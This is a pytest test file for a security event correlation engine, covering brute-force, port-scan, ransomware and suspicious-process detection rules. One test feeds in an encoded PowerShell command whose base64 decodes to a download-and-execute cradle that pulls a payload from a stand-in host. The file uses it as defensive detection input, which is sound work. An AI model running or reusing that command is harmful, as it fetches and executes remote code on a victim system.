"""Tests for correlation engine."""

from datetime import UTC, datetime, timedelta
from unittest.mock import MagicMock

import pytest
from app.services.correlation_engine import (
    KILL_CHAIN_STAGES,
    SEVERITY_POINTS,
    CorrelationEngine,
    StateTracker,
    _compile_rule_patterns,
    _get_default_rules,
)


@pytest.fixture
def engine():
    eng = CorrelationEngine()
    eng._redis_client = MagicMock()
    return eng


class TestStateTracker:
    def test_start_session(self):
        st = StateTracker()
        st.start_session("test-1", {"rule": "brute_force"})
        session = st.get_session("test-1")
        assert session is not None
        assert session["metadata"]["rule"] == "brute_force"
        assert len(session["events"]) == 0

    def test_add_event(self):
        st = StateTracker()
        event = {"message": "Failed password for root", "source_ip": "10.0.0.1"}
        st.add_event("brute_1", event)
        session = st.get_session("brute_1")
        assert len(session["events"]) == 1

    def test_close_session(self):
        st = StateTracker()
        st.start_session("s1")
        closed = st.close_session("s1")
        assert closed is not None
        assert st.get_session("s1") is None

    def test_cleanup_old_sessions(self):
        st = StateTracker()
        st.start_session("old")
        session = st.get_session("old")
        session["start_time"] = datetime.now(UTC) - timedelta(hours=48)
        st.cleanup_old_sessions(max_age_hours=24)
        assert st.get_session("old") is None


class TestDefaultRules:
    def test_all_rules_have_required_fields(self):
        rules = _get_default_rules()
        required = {"name", "description", "severity", "correlation_type", "conditions"}
        for rule in rules:
            for field in required:
                assert field in rule, f"Rule '{rule.get('name')}' missing '{field}'"

    def test_all_severities_valid(self):
        rules = _get_default_rules()
        valid = {"critical", "high", "medium", "low", "info"}
        for rule in rules:
            assert rule["severity"] in valid, f"Invalid severity in '{rule['name']}'"

    def test_all_types_valid(self):
        rules = _get_default_rules()
        valid = {"threshold", "sequence", "aggregation", "pattern"}
        for rule in rules:
            assert rule["correlation_type"] in valid, f"Invalid type in '{rule['name']}'"

    def test_rules_have_mitre(self):
        rules = _get_default_rules()
        for rule in rules:
            assert "mitre_techniques" in rule, f"'{rule['name']}' missing mitre_techniques"

    def test_rules_have_kill_chain(self):
        rules = _get_default_rules()
        for rule in rules:
            assert (
                rule["kill_chain_stage"] in KILL_CHAIN_STAGES
            ), f"Invalid kill chain in '{rule['name']}'"


class TestRuleMatching:
    def test_threshold_rule_brute_force(self, engine):
        event = {
            "message": "Failed password for root from 10.0.0.1 port 22 ssh2",
            "level": "error",
            "source_ip": "10.0.0.1",
        }
        for _ in range(5):
            result = engine.analyze([event])
        assert len(result) > 0
        brute_force_alerts = [a for a in result if a.get("rule_name") == "brute_force_ssh"]
        assert (
            len(brute_force_alerts) > 0
        ), f"Expected brute_force_ssh alert, got: {[a.get('rule_name') for a in result]}"

    def test_threshold_rule_below_threshold(self, engine):
        event = {
            "message": "Failed password for root from 10.0.0.1",
            "level": "error",
            "source_ip": "10.0.0.2",
        }
        result = engine.analyze([event])
        assert len(result) == 0

    def test_port_scan_detection(self, engine):
        event = {
            "message": "Connection attempt to port 22 from 10.0.0.1 syn",
            "category": "network",
            "source_ip": "10.0.0.3",
        }
        for _ in range(10):
            result = engine.analyze([event])
        assert len(result) > 0

    def test_malware_detection(self, engine):
        event = {
            "message": "Ransomware detected on endpoint: file encryption in progress",
            "level": "critical",
        }
        for _ in range(2):
            result = engine.analyze([event])
        assert len(result) > 0
        assert result[0]["rule_name"] == "malware_indicators"

    def test_suspicious_process(self, engine):
        event = {
            "message": "powershell -encodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AbQBhAGwAaQBjAGkAbwB1AHMALgBjAG8AbQAvAHAAYQB5AGwAbwBhAGQAJwApAA== --ExecutionPolicy Bypass",  # noqa: E501
        }
        for _ in range(3):
            result = engine.analyze([event])
        assert len(result) > 0
        assert result[0]["rule_name"] == "suspicious_process"

    def test_no_match_for_normal_event(self, engine):
        event = {
            "message": "User logged in successfully from 10.0.0.1",
            "level": "info",
            "source_ip": "10.0.0.1",
        }
        result = engine.analyze([event])
        assert len(result) == 0


class TestAlertCreation:
    def test_alert_has_required_fields(self, engine):
        event = {
            "message": "Failed password for root from 10.0.0.1 port 22",
            "level": "error",
            "source_ip": "10.0.0.1",
        }
        for _ in range(5):
            result = engine.analyze([event])
        assert result  # threshold 5 reached
        alert = result[0]
        assert "rule_name" in alert
        assert "severity" in alert
        assert "risk_score" in alert
        assert "confidence" in alert
        assert "mitre_techniques" in alert
        assert "kill_chain_stage" in alert

    def test_risk_score_increases_with_events(self, engine):
        event = {
            "message": "Failed password for admin from 10.0.0.5 port 22",
            "level": "error",
            "source_ip": "10.0.0.5",
        }
        for _ in range(5):
            result = engine.analyze([event])
        brute_force_alerts = [a for a in result if a.get("rule_name") == "brute_force_ssh"]
        assert len(brute_force_alerts) > 0
        alert = brute_force_alerts[0]
        base = SEVERITY_POINTS.get("high", 75)
        assert alert["risk_score"] >= base

    def test_confidence_calculation(self, engine):
        event = {
            "message": "Failed password for root from 10.0.0.6 port 22",
            "level": "error",
            "source_ip": "10.0.0.6",
        }
        for _ in range(5):
            result = engine.analyze([event])
        brute_force_alerts = [a for a in result if a.get("rule_name") == "brute_force_ssh"]
        assert len(brute_force_alerts) > 0
        alert = brute_force_alerts[0]
        assert 0 < alert["confidence"] <= 1.0

    def test_enable_disable_rule(self, engine):
        assert engine.disable_rule("port_scan") is True
        assert engine.disable_rule("nonexistent") is False
        assert engine.enable_rule("port_scan") is True


class TestStatistics:
    def test_statistics_structure(self, engine):
        stats = engine.get_statistics()
        assert "total_rules" in stats
        assert "enabled_rules" in stats
        assert "rules_by_type" in stats
        assert "rules_by_severity" in stats


class TestPatternCompilation:
    def test_compile_rule_patterns(self):
        rule = {
            "name": "test",
            "conditions": [
                {"field": "message", "pattern": "test.*pattern"},
            ],
        }
        compiled = _compile_rule_patterns(rule)
        assert "_pattern_re" in compiled["conditions"][0]
        assert compiled["conditions"][0]["_pattern_re"].search("this is a test pattern")
        assert not compiled["conditions"][0]["_pattern_re"].search("no match here")
